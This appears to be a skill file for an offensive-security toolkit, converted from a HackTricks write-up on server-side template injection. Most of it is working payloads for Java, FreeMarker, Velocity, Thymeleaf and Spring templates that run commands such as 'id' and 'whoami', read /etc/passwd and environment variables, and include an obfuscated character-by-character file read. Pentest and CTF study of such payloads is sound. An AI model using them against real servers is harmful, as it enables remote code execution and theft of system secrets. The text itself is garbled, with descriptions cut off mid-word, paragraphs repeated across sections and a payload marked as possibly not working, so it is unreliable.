---
id: challenge-ssti-server-side-template-injection-c3be51
name: SSTI (Server Side Template Injection)
description: Server-side template injection is a vulnerability that occurs when an attacker can inject malicious code into a template that is executed on the server. This vulnerability can be found in various technologies, including Jinja. Jinja is a popular template engine used in web applications. Let's consider an example that demonstrates a vulnerable code snippet using Jinja: In this vulnerable code, the name parameter from the user's request is directly passed into the template using the render function. This can potentially allow an attacker to inject malicious code into the name parameter, leading 
category: web
triggers: [ssti server side template injection, xss, unknown, ssti, server, side, template, injection]
tools: [burpsuite, curl, netcat, python, strings, file, john]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-857384b3c718
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# SSTI (Server Side Template Injection)

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-857384b3c718.json` (`TECH-CAEFAF7F76CB135A`)
**Source validation:** `imported`

## When to use

- SSTI (Server Side Template Injection)
- xss
- Unknown

## Steps

### 1. What is SSTI (Server-Side Template Injection)

Server-side template injection is a vulnerability that occurs when an attacker can inject malicious code into a template that is executed on the server. This vulnerability can be found in various technologies, including Jinja. Jinja is a popular template engine used in web applications. Let's consider an example that demonstrates a vulnerable code snippet using Jinja: In this vulnerable code, the name parameter from the user's request is directly passed into the template using the render functio

```python
output = template.render(name=request.args.get('name'))
```

### 2. What is SSTI (Server-Side Template Injection) (command 2)

Server-side template injection is a vulnerability that occurs when an attacker can inject malicious code into a template that is executed on the server. This vulnerability can be found in various technologies, including Jinja. Jinja is a popular template engine used in web applications. Let's consider an example that demonstrates a vulnerable code snippet using Jinja: In this vulnerable code, the name parameter from the user's request is directly passed into the template using the render functio Documented artifact: http://vulnerable-website.com/?name={{bad-stuff-here}}

### 3. [TInjA](https://github.com/Hackmanit/TInjA)

an efficient SSTI + CSTI scanner which utilizes novel polyglots

```bash
tinja url -u "http://example.com/?name=Kirlia" -H "Authentication: Bearer ey..."
tinja url -u "http://example.com/" -d "username=Kirlia"  -c "PHPSESSID=ABC123..."
```

### 4. Java

Java - Basic injection Java - Retrieve the system’s environment variables Java - Retrieve /etc/passwd

```bash
${7*7}
${{7*7}}
${class.getClassLoader()}
${class.getResource("").getPath()}
${class.getResource("../../../../../index.htm").getContent()}
// if ${...} doesn't work try #{...}, *{...}, @{...} or ~{...}.
```

### 5. Java (command 2)

Java - Basic injection Java - Retrieve the system’s environment variables Java - Retrieve /etc/passwd

```bash
${T(java.lang.System).getenv()}
```

### 6. Java (command 3)

Java - Basic injection Java - Retrieve the system’s environment variables Java - Retrieve /etc/passwd

```bash
${T(java.lang.Runtime).getRuntime().exec('cat etc/passwd')}

${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(T(java.lang.Character).toString(99).concat(T(java.lang.Character).toString(97)).concat(T(java.lang.Character).toString(116)).concat(T(java.lang.Character).toString(32)).concat(T(java.lang.Character).toString(47)).concat(T(java.lang.Character).toString(101)).concat(T(java.lang.Character).toString(116)).concat(T(java.lang.Character).toString(99)).concat(T(java.lang.Character).toString(47)).concat(T(java.lang.Character).toString(112)).concat(T(java.lang.Character).toString(97)).concat(T(java.lang.Character).toString(115)).concat(T(java.lang.Character).toString(115)).concat(T(java.lang.Character).toString(119)).concat(T(java.lang.Character).toString(100))).getInputStream())}
```

### 7. FreeMarker (Java)

You can try your payloads at https://try.freemarker.apache.org {{7*7}} = {{7*7}} ${7*7} = 49 {7*7} = 49 -- (legacy) ${7*'7'} Nothing ${foobar} Freemarker - Sandbox bypass ⚠️ only works on Freemarker versions below 2.3.30 More information In FreeMarker section of https://portswigger.net/research/server-side-template-injection https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#freemarker

```bash
${dwf.newInstance(ec,null)("id")}
```

**Expected:** ${ ex("id")} [#assign ex = 'freemarker.template.utility.Execute'?new()]${ ex('id')} ${"freemarker.template.utility.Execute"?new()("id")} ${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}

### 8. Velocity (Java)

More information In Velocity section of https://portswigger.net/research/server-side-template-injection https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#velocity

```bash
// I think this doesn't work
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("whoami"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])
$str.valueOf($chr.toChars($out.read()))
#end

// This should work?
#set($s="")
#set($stringClass=$s.getClass())
#set($runtime=$stringClass.forName("java.lang.Runtime").getRuntime())
#set($process=$runtime.exec("cat%20/flag563378e453.txt"))
#set($out=$process.getInputStream())
#set($null=$process.waitFor() )
#foreach($i+in+[1..$out.available()])
$out.read()
#end
```

### 9. Thymeleaf

In Thymeleaf, a common test for SSTI vulnerabilities is the expression ${7*7}, which also applies to this template engine. For potential remote code execution, expressions like the following can be used: SpringEL: ${T(java.lang.Runtime).getRuntime().exec('calc')} OGNL: ${#rt = @java.lang.Runtime@getRuntime(),#rt.exec("calc")} Thymeleaf requires these expressions to be placed within specific attributes. However, _expression inlining_ is supported for other template locations, using syntax like [[

```bash
#{selection.__${sel.code}__}
```

### 10. Thymeleaf (command 2)

In Thymeleaf, a common test for SSTI vulnerabilities is the expression ${7*7}, which also applies to this template engine. For potential remote code execution, expressions like the following can be used: SpringEL: ${T(java.lang.Runtime).getRuntime().exec('calc')} OGNL: ${#rt = @java.lang.Runtime@getRuntime(),#rt.exec("calc")} Thymeleaf requires these expressions to be placed within specific attributes. However, _expression inlining_ is supported for other template locations, using syntax like [[ Documented artifact:

### 11. Thymeleaf (command 3)

In Thymeleaf, a common test for SSTI vulnerabilities is the expression ${7*7}, which also applies to this template engine. For potential remote code execution, expressions like the following can be used: SpringEL: ${T(java.lang.Runtime).getRuntime().exec('calc')} OGNL: ${#rt = @java.lang.Runtime@getRuntime(),#rt.exec("calc")} Thymeleaf requires these expressions to be placed within specific attributes. However, _expression inlining_ is supported for other template locations, using syntax like [[ Documented artifact: http://localhost:8082/(7*7) http://localhost:8082/(${T(java.lang.Runtime).getRuntime().exec('calc')})

### 12. Spring Framework (Java)

Bypass filters Multiple variable expressions can be used, if ${...} doesn't work try #{...}, *{...}, @{...} or ~{...}. Read /etc/passwd Custom Script for payload generation More Information Thymleaf SSTI Payloads all the things

```bash
*{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```

## Placeholders to review

`PHPSESSID`, `ABC123`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
